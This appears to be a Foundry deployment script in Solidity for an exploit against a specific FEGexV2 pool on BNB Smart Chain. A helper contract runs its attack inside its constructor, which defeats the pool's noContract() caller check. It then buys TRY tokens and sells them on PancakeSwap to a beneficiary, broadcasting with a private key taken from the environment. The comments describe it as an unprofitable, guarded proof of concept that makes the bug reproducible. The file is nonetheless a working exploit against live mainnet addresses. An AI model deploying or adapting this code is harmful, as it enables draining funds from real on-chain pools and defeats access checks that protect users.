// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IFEGexV2View {
    function Token() external view returns (address);
    function Wrap() external view returns (address);
    function getBalance(address) external view returns (uint256);
}
interface IPancakeRouter {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external;
}

/// @notice EX-402 NO-GO demo helper. Deployed inside a single CREATE tx so that
/// extcodehash(msg.sender)==0 passes FEGexV2.noContract(); calls BUY(TRY) with ETH,
/// then sells TRY on PancakeSwap to the beneficiary. At the pinned fresh state this is
/// net-negative (gross max ~0.0000192 BNB < gas); it exists only to make the bug path
/// auditable/reproducible. Do NOT expect profit.
contract Pbc26ReverseArb {
    constructor(address router, address wbnb, address tryToken, address pool, address payable beneficiary) payable {
        (bool ok, ) = pool.call{value: msg.value}(abi.encodeWithSignature("BUY(address,uint256)", address(this), 0));
        require(ok, "BUY failed");
        uint256 bal = IERC20(tryToken).balanceOf(address(this));
        IERC20(tryToken).approve(router, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = tryToken;
        path[1] = wbnb;
        IPancakeRouter(router).swapExactTokensForETHSupportingFeeOnTransferTokens(bal, 0, path, beneficiary, block.timestamp);
    }
    receive() external payable {}
}

/// @notice EX-402 Fegex P_bc26 TRY reserve arb — NO-GO demonstration script.
/// Dry-run by default. Broadcasts ONLY when CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX402_NO_GO
/// and PRIVATE_KEY (uint) are present in env. Never commit key values.
contract FegexPbc26Demo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    uint256 constant CHAIN_ID = 56;
    address constant POOL = 0xbc26Fac021Ee15dEE618c5B67c17a2Fc6eFA430D;
    address constant TRY = 0xc12eCeE46ed65D970EE5C899FCC7AE133AfF9b03;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant fBNB = 0x87b1AccE6a1958E522233A737313C086551a5c76;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    bytes32 constant POOL_HASH = 0x96982ea9fe7b660077cc57ef16a0e069d1240231fa3b17024a524bada6ee8c34;
    uint256 constant RECORD_TRY = 707951832946855948;
    uint256 constant RECORD_WRAP = 995814709563578;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX402_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == CHAIN_ID, "ABORT: wrong chain id (want BSC 56)");
        require(POOL.code.length == 24558, "ABORT: pool bytecode size changed");
        require(POOL.codehash == POOL_HASH, "ABORT: pool codehash changed");
        require(IFEGexV2View(POOL).Token() == TRY, "ABORT: pool Token() changed");
        require(IFEGexV2View(POOL).Wrap() == fBNB, "ABORT: pool Wrap() changed");
        require(IFEGexV2View(POOL).getBalance(TRY) == RECORD_TRY, "ABORT: record TRY changed");
        require(IFEGexV2View(POOL).getBalance(fBNB) == RECORD_WRAP, "ABORT: record fBNB changed");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        uint256 inputWei = vm.envOr("INPUT_WEI", uint256(150_000_000_000_000)); // 0.00015 BNB
        require(inputWei <= 500_000_000_000_000, "ABORT: input exceeds MAX_IN_RATIO demo cap 0.0005 BNB");
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;

        if (!armed) {
            _log("DRY_RUN: preflight OK. FEGex P_bc26 records unchanged; live SELL direction reverts ERR_MATH_APPROX,");
            _log("reverse BUY->Pancake direction has max gross ~0.0000192 BNB < gas ~0.000028 BNB (net negative).");
            _log("VERDICT NO-GO: dust < $5. Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX402_NO_GO and PRIVATE_KEY only for demo.");
            return;
        }

        address payable beneficiary = payable(vm.envOr("BENEFICIARY", msg.sender));
        require(beneficiary != address(0), "ABORT: zero beneficiary");
        vm.startBroadcast(pk);
        new Pbc26ReverseArb{value: inputWei}(ROUTER, WBNB, TRY, POOL, beneficiary);
        vm.stopBroadcast();
        _log("BROADCASTED NO-GO demo: deployed Pbc26ReverseArb; expected loss versus gas+bridge; do not repeat.");
    }
}
